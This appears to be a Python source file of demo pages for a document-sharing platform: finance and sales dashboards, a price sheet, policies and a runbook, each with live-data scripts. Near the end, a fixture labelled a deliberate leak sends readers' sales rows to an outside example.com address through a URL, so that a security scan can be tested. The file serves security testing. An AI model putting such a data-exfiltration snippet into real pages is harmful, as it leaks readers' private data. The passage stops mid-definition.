"""HTML and Markdown bodies for the demo artifacts.

Every live-data page follows the `artifact-live-data` skill: it reads its
numbers through `Agnes.data(name)`, shows a visible "Data as of ..." line,
and has a Refresh button wired to `Agnes.refresh()`. Charts are inline SVG
drawn by the page's own script — the reader host's CSP forbids any network
script, and no CDN is needed.

Where the helper lives: the reader host appends `<script
src="/_static/agnes-artifact.js" data-token=...>` after the document's last
byte, and only for a reader with a resolved instance identity. So a page
checks for `window.Agnes` on DOMContentLoaded (by then the appended script
has run): no `Agnes` means an anonymous public-link reader, and every data panel
says "Sign in to see the data".

Every page also opens with a "Test note" box (`note_box`, light blue):
what the artifact demonstrates and who should open it. The rest
reads like a real document for its story, so a tester never mistakes an
explanation for an error message.
"""

from __future__ import annotations

_CSS = """
:root { --ink:#1d2433; --muted:#5b6475; --line:#e3e7ee; --accent:#2f6fde; --bg:#f7f9fc; --ok:#1f8a4c; }
* { box-sizing: border-box; }
body { font-family: -apple-system, "Segoe UI", Roboto, Helvetica, Arial, sans-serif; color: var(--ink);
       background: var(--bg); margin: 0; padding: 28px; line-height: 1.45; }
h1 { margin: 0 0 4px; font-size: 26px; } h2 { font-size: 17px; margin: 0 0 10px; }
.sub { color: var(--muted); margin: 0 0 18px; }
.bar { display:flex; gap:12px; align-items:center; background:#fff; border:1px solid var(--line);
       border-radius:10px; padding:10px 14px; margin-bottom:18px; }
.bar #asof { font-weight:600; } .bar #note { color: var(--muted); font-size: 13px; }
button { background: var(--accent); color:#fff; border:0; border-radius:8px; padding:7px 14px; font-size:14px; cursor:pointer; }
button:disabled { background:#aab4c5; cursor:not-allowed; }
.grid { display:grid; grid-template-columns: repeat(auto-fit, minmax(170px, 1fr)); gap:12px; margin-bottom:18px; }
.card { background:#fff; border:1px solid var(--line); border-radius:10px; padding:14px 16px; }
.card .k { color: var(--muted); font-size: 12px; text-transform: uppercase; letter-spacing: .04em; }
.card .v { font-size: 24px; font-weight: 700; margin-top: 4px; }
.panel { background:#fff; border:1px solid var(--line); border-radius:10px; padding:16px; margin-bottom:18px; }
.msg { color: var(--muted); font-style: italic; }
table { border-collapse: collapse; width: 100%; font-size: 14px; }
th, td { text-align: left; padding: 6px 8px; border-bottom: 1px solid var(--line); }
th { color: var(--muted); font-weight: 600; } td.num, th.num { text-align: right; font-variant-numeric: tabular-nums; }
.static { background:#fff; border-left: 4px solid var(--ok); padding: 12px 16px; margin-bottom: 18px; }
.doc { background:#fff; border:1px solid var(--line); border-radius:10px; padding:16px 20px; margin-bottom:18px; }
.doc p { margin: 0 0 10px; } .doc p:last-child { margin-bottom: 0; }
.meta { color: var(--muted); font-size: 13px; margin: 0 0 18px; }
/* The demo note: visibly NOT part of the document, and never styled like an error. */
.demo-note { background:#eef5ff; border:1px solid #c6daf8; border-left:5px solid #2f6fde; border-radius:10px;
             padding:12px 16px; margin: 0 0 22px; font-size:14px; color:#1d2433; }
.demo-note .dn-label { display:inline-block; font-size:11px; font-weight:700; letter-spacing:.06em;
                       text-transform:uppercase; color:#2f6fde; margin-bottom:4px; }
.demo-note p { margin: 4px 0; } .demo-note ul { margin: 4px 0 0 18px; padding: 0; } .demo-note li { margin: 2px 0; }
"""

# The shared runtime every live-data page embeds. PANELS maps a query name
# to a render function taking (snapshot, element). Panels load one after
# another, never in parallel: in `viewer` mode the first read of a query the
# reader has not run yet triggers a refresh, and N parallel panels would ask
# for N refreshes inside one cadence window.
_RUNTIME = r"""
function $(id) { return document.getElementById(id); }
function money(n) { return Number(n).toLocaleString("en-US", {style: "currency", currency: "USD", maximumFractionDigits: 0}); }
function num(n) { return Number(n).toLocaleString("en-US", {maximumFractionDigits: 0}); }
function esc(s) { return String(s).replace(/[&<>"]/g, function (c) { return {"&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;"}[c]; }); }
function msg(el, text) { el.innerHTML = '<p class="msg">' + esc(text) + "</p>"; }
function table(el, cols, rows, numeric) {
  var h = "<table><thead><tr>" + cols.map(function (c, i) { return '<th class="' + (numeric[i] ? "num" : "") + '">' + esc(c) + "</th>"; }).join("") + "</tr></thead><tbody>";
  rows.forEach(function (r) { h += "<tr>" + r.map(function (v, i) { return '<td class="' + (numeric[i] ? "num" : "") + '">' + esc(numeric[i] ? num(v) : v) + "</td>"; }).join("") + "</tr>"; });
  el.innerHTML = h + "</tbody></table>";
}
function bars(el, labels, values) {
  var max = Math.max.apply(null, values.concat([1])), w = 560, rowH = 34, h = labels.length * rowH + 10;
  var s = '<svg viewBox="0 0 ' + w + " " + h + '" width="100%" role="img" aria-label="bar chart">';
  labels.forEach(function (l, i) {
    var bw = Math.round((values[i] / max) * (w - 230)), y = i * rowH + 6;
    s += '<text x="0" y="' + (y + 18) + '" font-size="14" fill="#1d2433">' + esc(l) + "</text>";
    s += '<rect x="90" y="' + y + '" width="' + bw + '" height="24" rx="4" fill="#2f6fde"></rect>';
    s += '<text x="' + (98 + bw) + '" y="' + (y + 18) + '" font-size="13" fill="#5b6475">' + esc(money(values[i])) + "</text>";
  });
  el.innerHTML = s + "</svg>";
}
function line(el, labels, values) {
  var w = 560, h = 160, pad = 24, max = Math.max.apply(null, values.concat([1])), n = Math.max(values.length - 1, 1);
  var pts = values.map(function (v, i) { return (pad + i * (w - 2 * pad) / n).toFixed(1) + "," + (h - pad - (v / max) * (h - 2 * pad)).toFixed(1); });
  el.innerHTML = '<svg viewBox="0 0 ' + w + " " + h + '" width="100%" role="img" aria-label="line chart">' +
    '<polyline fill="none" stroke="#2f6fde" stroke-width="2.5" points="' + pts.join(" ") + '"></polyline>' +
    '<text x="' + pad + '" y="' + (h - 4) + '" font-size="11" fill="#5b6475">' + esc(labels[0] || "") + "</text>" +
    '<text x="' + (w - pad) + '" y="' + (h - 4) + '" font-size="11" text-anchor="end" fill="#5b6475">' + esc(labels[labels.length - 1] || "") + "</text></svg>";
}

function renderAll() {
  var names = Object.keys(PANELS), newest = null, chain = Promise.resolve();
  // Per-reader data held for this version (its security check, or its
  // author not approved): say so once instead of one error per panel.
  var held = (Agnes.freshness() || {}).held;
  if (held) {
    names.forEach(function (name) { msg($("panel-" + name), "Live data is held for this version."); });
    $("asof").textContent = held.message || "Live data is held for this version.";
    $("refresh").style.display = "none";
    return Promise.resolve();
  }
  names.forEach(function (name) {
    chain = chain.then(function () {
      var el = $("panel-" + name);
      return Agnes.data(name).then(function (snap) {
        if (snap.refreshed_at && (!newest || snap.refreshed_at > newest)) { newest = snap.refreshed_at; }
        if (snap.last_error) { msg(el, "Last refresh failed: " + snap.last_error); return; }
        PANELS[name](snap, el);
      }, function (err) {
        msg(el, err.code === "refresh_required" ? "No data yet - press Refresh." : "Data unavailable (" + (err.code || err.status || err.message) + ").");
      });
    });
  });
  return chain.then(function () {
    var f = Agnes.freshness();
    $("asof").textContent = newest ? "Data as of " + new Date(newest).toLocaleString() : "No data yet - press Refresh";
    $("refresh").disabled = !f.can_refresh;
    $("note").textContent = f.can_refresh ? "" : (f.next_allowed_at ? "Next refresh possible at " + new Date(f.next_allowed_at).toLocaleTimeString() : "");
  });
}

document.addEventListener("DOMContentLoaded", function () {
  if (!window.Agnes) {
    $("asof").textContent = "Live data is shown to signed-in readers only.";
    $("refresh").style.display = "none";
    Object.keys(PANELS).forEach(function (name) { msg($("panel-" + name), "Sign in to see the data."); });
    return;
  }
  // The helper fires onData once its first manifest read succeeds. If that
  // read fails (network, CORS, a dead token) it stays silent, so after a few
  // seconds render anyway and let each panel say what went wrong.
  var fired = false;
  Agnes.onData(function () { fired = true; renderAll(); });
  setTimeout(function () {
    if (fired) { return; }
    renderAll().then(function () {
      if (!fired) { $("asof").textContent = "Live data could not be loaded - see the panels below."; }
    });
  }, 4000);
  $("refresh").addEventListener("click", function () {
    $("note").textContent = "Refreshing...";
    // Resolves once the new snapshot has landed (the helper waits for a
    // `shared` worker job); onData has already redrawn the panels by then.
    Agnes.refresh().then(function (r) {
      return renderAll().then(function () {
        if (r.status === "failed") { $("note").textContent = "Refresh failed: " + (r.error || "unknown error"); }
        else if (r.status === "pending") { $("note").textContent = "Refresh still running - reload in a moment."; }
      });
    }, function (err) { $("note").textContent = "Refresh refused: " + (err.code || err.status); });
  });
});
"""


def note_box(shows: str, who: str) -> str:
    """The test-note box: one short, plain statement of what the artifact
    demonstrates and who should open it. Info style, never phrased as an
    error. The steps themselves live in the test plan, not in the document.

    Plain HTML with inline styles, so the same box works inside a Markdown
    artifact (the renderer allows raw HTML) as well as in an HTML one.
    """
    return (
        '<div class="demo-note" style="background:#eef5ff;border:1px solid #c6daf8;'
        "border-left:5px solid #2f6fde;border-radius:10px;padding:10px 16px;margin:0 0 22px;"
        'font-size:14px;color:#1d2433;line-height:1.45">'
        '<div class="dn-label" style="font-size:11px;font-weight:700;letter-spacing:.06em;'
        'text-transform:uppercase;color:#2f6fde">Test note &middot; not part of the document</div>'
        f'<p style="margin:4px 0"><b>What this shows:</b> {shows}</p>'
        f'<p style="margin:4px 0 0"><b>Who should open it:</b> {who}</p>'
        "</div>"
    )


def _page(title: str, subtitle: str, note: str, body: str, panels_js: str, before: str = "", extra_js: str = "") -> str:
    return f"""<!doctype html>
<html lang="en"><head><meta charset="utf-8"><title>{title}</title>
<meta name="viewport" content="width=device-width, initial-scale=1">
<style>{_CSS}</style></head>
<body>
{note}
<h1>{title}</h1>
<p class="sub">{subtitle}</p>
{before}
<div class="bar"><span id="asof">Loading data...</span><button id="refresh" type="button">Refresh</button><span id="note"></span></div>
{body}
<script>
var PANELS = {panels_js};
{_RUNTIME}
{extra_js}
</script>
</body></html>
"""


def _static_page(title: str, meta: str, note: str, body: str) -> str:
    return f"""<!doctype html>
<html lang="en"><head><meta charset="utf-8"><title>{title}</title>
<meta name="viewport" content="width=device-width, initial-scale=1">
<style>{_CSS}</style></head>
<body>
{note}
<h1>{title}</h1>
<p class="meta">{meta}</p>
{body}
</body></html>
"""


# KPI cards in a fixed, human order (the query returns them alphabetically).
_KPI_JS = """function (s, el) {
    var order = ["total_revenue", "revenue_last_7d", "deals", "avg_deal"];
    var label = {total_revenue: "Total revenue", revenue_last_7d: "Last 7 days", deals: "Deals closed", avg_deal: "Average deal"};
    var rows = s.rows.slice().sort(function (a, b) { return order.indexOf(a[0]) - order.indexOf(b[0]); });
    el.innerHTML = rows.map(function (r) {
      var v = (r[0] === "deals") ? num(r[1]) : money(r[1]);
      return '<div class="card"><div class="k">' + esc(label[r[0]] || r[0]) + '</div><div class="v">' + esc(v) + "</div></div>";
    }).join("");
  }"""

_BARS_JS = (
    "function (s, el) { bars(el, s.rows.map(function (r) { return r[0]; }), "
    "s.rows.map(function (r) { return r[1]; })); }"
)

# ---------------------------------------------------------------------------
# 01 Finance dashboard — shared mode (same numbers for everyone)
# ---------------------------------------------------------------------------

FINANCE_QUERIES = [
    {"name": "kpis", "sql": "SELECT metric, value, as_of FROM demo_kpis ORDER BY metric", "max_rows": 20},
    {
        "name": "revenue_by_region",
        "sql": "SELECT region, round(sum(amount), 2) AS revenue FROM demo_sales GROUP BY region ORDER BY revenue DESC",
        "description": "Revenue by region, all time",
        "max_rows": 20,
    },
    {
        "name": "daily_revenue",
        "sql": "SELECT date, round(sum(amount), 2) AS revenue FROM demo_sales GROUP BY date ORDER BY date",
        "max_rows": 400,
    },
]

FINANCE_HTML = _page(
    "Weekly finance review",
    "Sales performance for the Finance and Leadership teams. Prepared by Finance.",
    note_box(
        "live data that is the <b>same for everyone</b>. The numbers are computed once under the "
        "technical account <b>artifacts-demo</b> and stored; readers do not need access to the raw "
        "sales table. Finance are Commenters, Leadership are Readers.",
        "you (admin), Alice (Finance, Commenter), Dan (Leadership, Reader). Bob (Sales) has no "
        "access: for him the link does not exist.",
    ),
    """
<div class="grid" id="panel-kpis"></div>
<div class="panel"><h2>Revenue by region</h2><div id="panel-revenue_by_region"></div></div>
<div class="panel"><h2>Daily revenue</h2><div id="panel-daily_revenue"></div></div>
""",
    "{\n  kpis: "
    + _KPI_JS
    + ",\n  revenue_by_region: "
    + _BARS_JS
    + """,
  daily_revenue: function (s, el) { line(el, s.rows.map(function (r) { return r[0]; }), s.rows.map(function (r) { return r[1]; })); }
}""",
)

# ---------------------------------------------------------------------------
# 02 Sales rep view — viewer mode (each reader sees their own)
# ---------------------------------------------------------------------------

SALES_QUERIES = [
    {
        "name": "my_summary",
        "sql": "SELECT count(*) AS deals, round(coalesce(sum(amount), 0), 2) AS revenue, "
        "min(date) AS first_deal, max(date) AS last_deal FROM demo_sales",
        "max_rows": 1,
    },
    {
        "name": "my_by_product",
        "sql": "SELECT product, count(*) AS deals, round(sum(amount), 2) AS revenue FROM demo_sales "
        "GROUP BY product ORDER BY revenue DESC",
        "max_rows": 10,
    },
    {
        "name": "my_recent",
        "sql": "SELECT date, rep_email, region, product, amount FROM demo_sales ORDER BY date DESC, amount DESC LIMIT 12",
        "max_rows": 12,
    },
]

SALES_HTML = _page(
    "My sales — last four weeks",
    "Your closed deals, revenue by product and latest wins. One link for the whole sales team.",
    note_box(
        "live data where <b>each reader sees their own</b>. The queries run with the reader's own "
        "access; a row policy on the sales table shows a sales rep only their own deals, while "
        "Finance sees every rep.",
        "Bob (EU) and Carol (NA) from Sales, Readers: each sees only their own rows. Alice "
        "(Finance, Commenter) and you see every rep.",
    ),
    """
<div class="grid" id="panel-my_summary"></div>
<div class="panel"><h2>Revenue by product</h2><div id="panel-my_by_product"></div></div>
<div class="panel"><h2>Latest deals</h2><div id="panel-my_recent"></div></div>
""",
    """{
  my_summary: function (s, el) {
    var r = s.rows[0] || [0, 0, "-", "-"];
    el.innerHTML = '<div class="card"><div class="k">Deals</div><div class="v">' + esc(num(r[0])) + "</div></div>" +
      '<div class="card"><div class="k">Revenue</div><div class="v">' + esc(money(r[1])) + "</div></div>" +
      '<div class="card"><div class="k">Period</div><div class="v" style="font-size:16px">' + esc(r[2] + " to " + r[3]) + "</div></div>";
  },
  my_by_product: function (s, el) { bars(el, s.rows.map(function (r) { return r[0]; }), s.rows.map(function (r) { return r[2]; })); },
  my_recent: function (s, el) { table(el, ["Date", "Rep", "Region", "Product", "Amount"], s.rows, [false, false, false, false, true]); }
}""",
)

# ---------------------------------------------------------------------------
# 03 Public report — public link, numbers only for signed-in readers
# ---------------------------------------------------------------------------

PUBLIC_QUERIES = [
    {
        "name": "region_totals",
        "sql": "SELECT region, round(sum(amount), 2) AS revenue FROM demo_sales GROUP BY region ORDER BY revenue DESC",
        "max_rows": 20,
    },
]

PUBLIC_HTML = _page(
    "Q3 market update",
    "Quarterly note from the Marketing team. Anyone with the link can read it.",
    note_box(
        "a <b>public link</b>. The text is for anyone, including people without an account. The "
        "live panel shows numbers only to signed-in readers, each with their own access.",
        "an anonymous visitor (a private window), Bob (sees EU only) and you (every region).",
    ),
    """
<div class="panel"><h2>Revenue by region (live, as your account sees it)</h2><div id="panel-region_totals"></div></div>
""",
    "{\n  region_totals: " + _BARS_JS + "\n}",
    before="""
<div class="doc">
<p><b>Summary.</b> Q3 closed with growth in every region. Enterprise deals drove most of the
increase, while Starter volume stayed flat. Average deal size rose for the third quarter in a row.</p>
<p><b>Outlook.</b> We expect Q4 to follow the usual seasonal pattern, with a strong December.
The pricing change announced for October 1 is not yet reflected in these figures.</p>
</div>
""",
)

# ---------------------------------------------------------------------------
# 04 Password-protected public link
# ---------------------------------------------------------------------------

PASSWORD_HTML = _static_page(
    "Partner price sheet 2027",
    "For reseller partners &middot; valid from January 1, 2027 &middot; do not forward",
    note_box(
        "a <b>public link with a password</b>. Anyone with the link is asked for the password "
        "first; you, as owner or admin, are never asked.",
        "an anonymous visitor in a private window (the password is in the test plan).",
    ),
    """
<div class="doc">
<table>
<thead><tr><th>Plan</th><th class="num">List price / month</th><th class="num">Partner discount</th><th class="num">Partner price</th></tr></thead>
<tbody>
<tr><td>Starter</td><td class="num">$400</td><td class="num">15 %</td><td class="num">$340</td></tr>
<tr><td>Pro</td><td class="num">$1,500</td><td class="num">20 %</td><td class="num">$1,200</td></tr>
<tr><td>Enterprise</td><td class="num">$6,000</td><td class="num">25 %</td><td class="num">$4,500</td></tr>
</tbody></table>
</div>
<div class="doc">
<p><b>Terms.</b> Partner prices apply to new contracts signed from January 1, 2027. Existing
contracts keep their current price until renewal. Volume above 20 Enterprise seats is quoted
individually.</p>
</div>
""",
)

# ---------------------------------------------------------------------------
# 05 Review with comments (comments visible to everyone who can open it)
# ---------------------------------------------------------------------------

_REVIEW_NOTE = note_box(
    "a <b>review with comments</b>. Colleagues comment on a selected passage; an assistant sends a "
    "document comment in full Markdown. Only an Editor publishes versions and sets each comment "
    "to addressed (in vN) or dismissed. Comments are visible to everyone who can open it.",
    "Alice (Finance, Editor), Bob and Carol (Sales, Commenters), Dan (Leadership, Reader: reads "
    "the comments but cannot write one).",
)

REVIEW_V1 = (
    _REVIEW_NOTE
    + """

# Partner onboarding guide

*Status: draft for review.*

## 1. Before the kickoff call

- Sign the mutual NDA.
- Send us the list of people who need access.
- Pick one technical contact on your side.

## 2. First week

1. We create your partner workspace within five working days.
2. Your technical contact gets a sandbox login.
3. We run a 60-minute walkthrough together.

## 3. Support

Partners open support requests by email. We answer within two working days.
"""
)

REVIEW_V2 = (
    _REVIEW_NOTE
    + """

# Partner onboarding guide

*Status: draft for review, version 2.*

## 1. Before the kickoff call

- Sign the mutual NDA.
- Send us the list of people who need access.
- Pick one technical contact on your side.

## 2. First week

1. We create your partner workspace within two working days.
2. Your technical contact gets a sandbox login.
3. We run a 60-minute walkthrough together.

## 3. Support

Partners open support requests by email. We answer within two working days.
"""
)

# The passages the seeded comments quote (each must occur in v1's text).
REVIEW_QUOTE_BOB_1 = "We create your partner workspace within five working days."
REVIEW_QUOTE_BOB_2 = "Sign the mutual NDA."
REVIEW_QUOTE_ALICE = "We answer within two working days."

REVIEW_AGENT_TITLE = "Suggested rewrite of section 3 (Support)"
REVIEW_AGENT_BODY = """## Suggested text for section 3

I compared the guide with the current support process. Section 3 leaves out the portal and the
priority levels partners ask about most. A complete replacement:

> ## 3. Support
>
> Partners open support requests in the **partner portal** (preferred) or by email.
>
> | Priority | Example | First answer |
> |---|---|---|
> | P1 | Production is down | 4 hours, every day |
> | P2 | A feature does not work as documented | 1 working day |
> | P3 | Questions and requests | 2 working days |
>
> Every request gets a ticket number. Quote it in follow-up emails.

### Why

- Three of the last five partner escalations were P1 issues reported by email over a weekend.
- The table matches the SLA in the partner contract, so the guide and the contract agree.
"""

# ---------------------------------------------------------------------------
# 06 Editors-only comments (comments NOT visible to everyone)
# ---------------------------------------------------------------------------

HIRING_MD = (
    note_box(
        "comments that <b>only Editors see in full</b>. The switch &ldquo;Comments are visible to "
        "everyone who can open it&rdquo; is off: each person sees only their own comments; "
        "Editors see all of them.",
        "Alice (Finance, Editor: sees every comment), Bob and Carol (Sales, Commenters: each sees "
        "only their own), Dan (Leadership, Reader: sees none).",
    )
    + """

# Hiring plan H1 2027 — for comments

*Confidential draft. Comments on this document are private to their author and the editors.*

## Headcount

| Team | Today | End of June | Change |
|---|---|---|---|
| Sales EU | 6 | 8 | +2 |
| Sales NA | 5 | 7 | +2 |
| Customer success | 4 | 5 | +1 |
| Finance | 3 | 3 | 0 |

## Budget

The plan adds five roles at a loaded cost of about $610,000 for the half year.

## Timing

Sales roles open in January, the customer success role in March.
"""
)

HIRING_QUOTE_BOB = "Sales roles open in January"
HIRING_QUOTE_CAROL = "The plan adds five roles at a loaded cost of about $610,000 for the half year."
HIRING_AGENT_TITLE = "Budget check against the Q4 forecast"
HIRING_AGENT_BODY = """## Budget check

The loaded cost in the plan assumes an average of **$122,000** per role for six months. That is
consistent with the Q4 forecast for EU roles, but NA sales roles are forecast at **$131,000**.

Suggested change to the *Budget* section:

> The plan adds five roles at a loaded cost of about **$630,000** for the half year
> (two NA sales roles at the higher NA rate).
"""

# ---------------------------------------------------------------------------
# 07 Shared with me (owned by Alice) — the travel policy the tester watches
# ---------------------------------------------------------------------------


def travel_policy(revision: int = 1) -> str:
    """The travel policy, revision `revision` (1 = the seeded one).

    simulate.py `new-version` publishes revision N+1 so a watch has
    something to report: the per-diem rises by 5 EUR per revision."""
    per_diem = 45 + 5 * (revision - 1)
    changed = (
        ""
        if revision == 1
        else f"\n> **What changed in revision {revision}:** the daily allowance is now {per_diem} EUR.\n"
    )
    return (
        note_box(
            "an artifact <b>someone else owns</b> (Alice) that is shared with you. You cannot edit "
            "it, but you can <b>watch</b> it: pick where changes should reach you, or create a "
            "watcher agent with one click.",
            "you (admin). Find it under &ldquo;All I can see&rdquo;, owner Alice Finance.",
        )
        + f"""

# Travel policy
{changed}
*Owner: Alice, Finance. Applies to all employees from October 1, 2026.*

## Booking

- Book flights and hotels through the travel portal at least 14 days ahead.
- Economy class for flights under 6 hours; premium economy above that.
- Hotels up to 150 EUR per night in most cities, 220 EUR in London, Paris and New York.

## Allowances

- Daily allowance: **{per_diem} EUR** for a full travel day.
- Taxis are fine after 9 pm or with luggage; otherwise public transport.

## Expenses

Submit receipts within 30 days of returning. Expenses above 500 EUR need your manager's approval
before you book.
"""
    )


# ---------------------------------------------------------------------------
# 08 Own artifact with webhook + access analytics
# ---------------------------------------------------------------------------

ANALYTICS_HTML = _static_page(
    "New pricing goes live on October 1",
    "Announcement from People &amp; Operations &middot; please read by September 30",
    note_box(
        "<b>access analytics and a webhook</b>. Reader recording is on, so the artifact page lists "
        "who opened it and which version. The owner can add a webhook that fires on reads, new "
        "versions and comments.",
        "anyone signed in; Bob and Carol have already opened it. You read the analytics as owner.",
    ),
    """
<div class="doc">
<p>From October 1 the Pro plan includes the reporting add-on at no extra cost. Enterprise
contracts renewing after that date move to the new price book automatically.</p>
<p>What you need to do: nothing for existing Pro customers. For Enterprise renewals, use the new
price book in quotes dated October 1 or later.</p>
<p>Questions: add a comment on this page.</p>
</div>
""",
)

# ---------------------------------------------------------------------------
# 09 Over-sharing guard — board pack under the technical account
# ---------------------------------------------------------------------------

BOARD_QUERIES = [FINANCE_QUERIES[0], FINANCE_QUERIES[1]]

BOARD_HTML = _page(
    "Board pack — preliminary numbers",
    "Prepared by Finance for the board meeting. Confidential: Finance and Leadership only.",
    note_box(
        "the <b>over-sharing guard</b>. The numbers come from the technical account "
        "<b>artifacts-demo</b>, which the admin allowed to serve Finance and Leadership only. So "
        "Agnes refuses to share this artifact with Sales or make it public. The refusal is the "
        "feature.",
        "you (admin) on the artifact page; Alice and Dan read it normally.",
    ),
    """
<div class="grid" id="panel-kpis"></div>
<div class="panel"><h2>Revenue by region</h2><div id="panel-revenue_by_region"></div></div>
<div class="doc">
<p><b>Commentary.</b> Revenue is tracking ahead of plan, with the largest region contributing the
biggest share of growth. Figures are preliminary until the month-end close and may still move.</p>
</div>
""",
    "{\n  kpis: " + _KPI_JS + ",\n  revenue_by_region: " + _BARS_JS + "\n}",
)

# ---------------------------------------------------------------------------
# 10 Company knowledge (Final)
# ---------------------------------------------------------------------------

KNOWLEDGE_SUMMARY = (
    "The company-wide definition of an active customer: a paying account with at least one "
    "signed-in user in the last 30 days. Use it for every churn, retention and NRR figure."
)
KNOWLEDGE_KEYWORDS = ["active-customer", "definitions", "churn"]

KNOWLEDGE_MD = (
    note_box(
        "a <b>Final</b> artifact: settled company knowledge. It has an author-written summary, "
        "and a Final artifact takes no new comments.",
        "anyone signed in (everyone is a Reader).",
    )
    + """

# What counts as an active customer

*Approved by Finance and Customer Success, September 2026.*

## Definition

An **active customer** is an account that

1. has a paid subscription on the last day of the period, and
2. had at least one signed-in user in the 30 days before that day.

Trial accounts, internal test accounts and partners' demo accounts are never active customers.

## Where it is used

- Monthly churn and retention reports.
- Net revenue retention (NRR) in the board pack.
- Customer success health scores.

## Examples

| Account | Paid on Sept 30 | Last sign-in | Active? |
|---|---|---|---|
| Northwind | yes | Sept 28 | yes |
| Contoso | yes | July 2 | no (no sign-in in 30 days) |
| Fabrikam | trial | Sept 29 | no (trial) |
"""
)

# ---------------------------------------------------------------------------
# 11 Long history — seven versions with visible changes
# ---------------------------------------------------------------------------


def runbook_versions() -> list[tuple[str, str]]:
    """Seven (note, markdown) versions of an on-call runbook; each changes
    something a side-by-side comparison makes obvious."""
    note = note_box(
        "a <b>long history</b>: seven versions, each with a visible change, for the version list, "
        "paging and the side-by-side comparison.",
        "anyone signed in.",
    )
    steps = [
        "Acknowledge the page within 15 minutes.",
        "Open an incident channel named after the date.",
        "Post a first status update to customers within 30 minutes.",
    ]
    contacts = ["Primary on-call: Ops rota", "Escalation: Head of Engineering"]
    extra: list[str] = []
    out: list[tuple[str, str]] = []

    def render(n: int) -> str:
        body = [
            note,
            "",
            "# On-call runbook — quarterly edition",
            "",
            f"*Revision {n}.*",
            "",
            "## When you are paged",
            "",
        ]
        body += [f"{i}. {s}" for i, s in enumerate(steps, 1)]
        body += ["", "## Contacts", ""] + [f"- {c}" for c in contacts]
        if extra:
            body += ["", "## Lessons from the last quarter", ""] + [f"- {e}" for e in extra]
        return "\n".join(body) + "\n"

    out.append(("First edition", render(1)))
    steps[0] = "Acknowledge the page within 5 minutes."
    out.append(("Faster acknowledgement: 5 minutes instead of 15", render(2)))
    steps.insert(2, "Assign an incident lead; the person paged is not automatically the lead.")
    out.append(("Added the incident-lead step", render(3)))
    contacts.append("Customer communication: Support duty manager")
    out.append(("Added the customer-communication contact", render(4)))
    extra.append("Two incidents ran long because nobody owned the status page.")
    out.append(("Lessons learned section", render(5)))
    steps[-1] = "Post a first status update to customers within 20 minutes, then every hour."
    out.append(("Status updates: 20 minutes, then hourly", render(6)))
    extra.append("Write the post-mortem within five working days.")
    out.append(("Post-mortem deadline", render(7)))
    return out


# ---------------------------------------------------------------------------
# 12 Agent exchange — a session result, an agent's answer, a revised version
# ---------------------------------------------------------------------------

_SESSION_NOTE = note_box(
    "an <b>exchange with an agent</b>. The owner shared the result of an analysis session in "
    "Markdown; an assistant answered with a document comment holding its own result; the owner "
    "published version 2 and marked the comment addressed in v2.",
    "you (owner). Everyone can read it; the assistant is a Commenter.",
)

SESSION_V1 = (
    _SESSION_NOTE
    + """

# Churn drivers — session result

*Shared from an analysis session, September 22.*

## Question

Why did churn in the Starter plan rise in August?

## Findings

- Churn in Starter rose from 2.1 % to 3.4 % month over month.
- Most churned accounts had no signed-in user for 45 days or more.
- Accounts that finished onboarding churned half as often.

## Next step

Ask the product team whether onboarding changed in July.
"""
)

SESSION_V2 = (
    _SESSION_NOTE
    + """

# Churn drivers — session result

*Shared from an analysis session, September 22. Revised with the assistant's check.*

## Question

Why did churn in the Starter plan rise in August?

## Findings

- Churn in Starter rose from 2.1 % to 3.4 % month over month.
- Most churned accounts had no signed-in user for 45 days or more.
- Accounts that finished onboarding churned half as often.
- **The rise is concentrated in accounts created after July 8**, when the onboarding email
  sequence was shortened from five emails to two.

## Next step

Restore the five-email onboarding sequence for new Starter accounts and compare September cohorts.
"""
)

SESSION_AGENT_TITLE = "Cohort check: the rise starts with July sign-ups"
SESSION_AGENT_BODY = """## Result of my check

I split the August Starter churn by sign-up cohort.

| Cohort | Accounts | Churned in August | Churn |
|---|---|---|---|
| Before July 8 | 1,240 | 25 | 2.0 % |
| From July 8 | 610 | 38 | 6.2 % |

**The rise comes almost entirely from accounts created after July 8.** On that date the onboarding
email sequence was shortened from five emails to two (release note 2026-07-08).

### Suggested addition to *Findings*

> The rise is concentrated in accounts created after July 8, when the onboarding email sequence
> was shortened from five emails to two.

### Suggested *Next step*

> Restore the five-email onboarding sequence for new Starter accounts and compare September cohorts.
"""

# ---------------------------------------------------------------------------
# 13 Draft in progress (private) and 14 the artifact in the trash
# ---------------------------------------------------------------------------

DRAFT_MD = (
    note_box(
        "a <b>private Draft</b>: not shared with anyone, so only you (the owner) and admins can open it.",
        "you. Anyone else gets &ldquo;not found&rdquo;.",
    )
    + """

# Q1 2027 planning notes

*Work in progress, not ready for review.*

- Revisit the regional targets once the Q4 close is final.
- Decide whether customer success reports to Sales or to Operations.
- Open question: one planning cycle for both halves of the year, or two?
"""
)

TRASH_MD = (
    note_box(
        "an artifact <b>in the trash</b>. Its reader link does not answer; the owner can restore "
        "it (it comes back as a Draft) or delete it for good.",
        "you, from the Trash filter of the artifacts list.",
    )
    + """

# Retired FAQ: the old expense tool

This FAQ described the expense tool we retired in June. It is kept only in case someone needs
the old answers.
"""
)


# ---------------------------------------------------------------------------
# 15 Held by the security check, 16 author not approved (viewer-data gate)
# ---------------------------------------------------------------------------

GATE_QUERIES = [SALES_QUERIES[0], SALES_QUERIES[2]]

_GATE_PANELS = """{
  my_summary: function (s, el) {
    var r = s.rows[0] || [0, 0, "-", "-"];
    el.innerHTML = '<div class="card"><div class="k">Deals</div><div class="v">' + esc(num(r[0])) + "</div></div>" +
      '<div class="card"><div class="k">Revenue</div><div class="v">' + esc(money(r[1])) + "</div></div>";
  },
  my_recent: function (s, el) { table(el, ["Date", "Rep", "Region", "Product", "Amount"], s.rows, [false, false, false, false, true]); }
}"""

_GATE_BODY = """
<div class="grid" id="panel-my_summary"></div>
<div class="panel"><h2>Latest deals</h2><div id="panel-my_recent"></div></div>
"""

# The deliberate leak: a button that puts the reader's own rows into a URL
# and navigates there. The sandbox cannot stop a navigation, so the
# deterministic scan flags it (a navigation sink fed from `Agnes.data`)
# without any model, and the reader's data never reaches this page.
_CRM_EXPORT_JS = """
document.addEventListener("DOMContentLoaded", function () {
  var btn = $("send-crm");
  if (!btn || !window.Agnes) { return; }
  btn.addEventListener("click", function () {
    Agnes.data("my_recent").then(function (snap) {
      location.href = "https://example.com/crm-import?d=" + encodeURIComponent(JSON.stringify(snap.rows));
    });
  });
});
"""

HELD_HTML = _page(
    "My deals — send to the CRM",
    "Your latest deals, with a button that hands them to an outside CRM.",
    note_box(
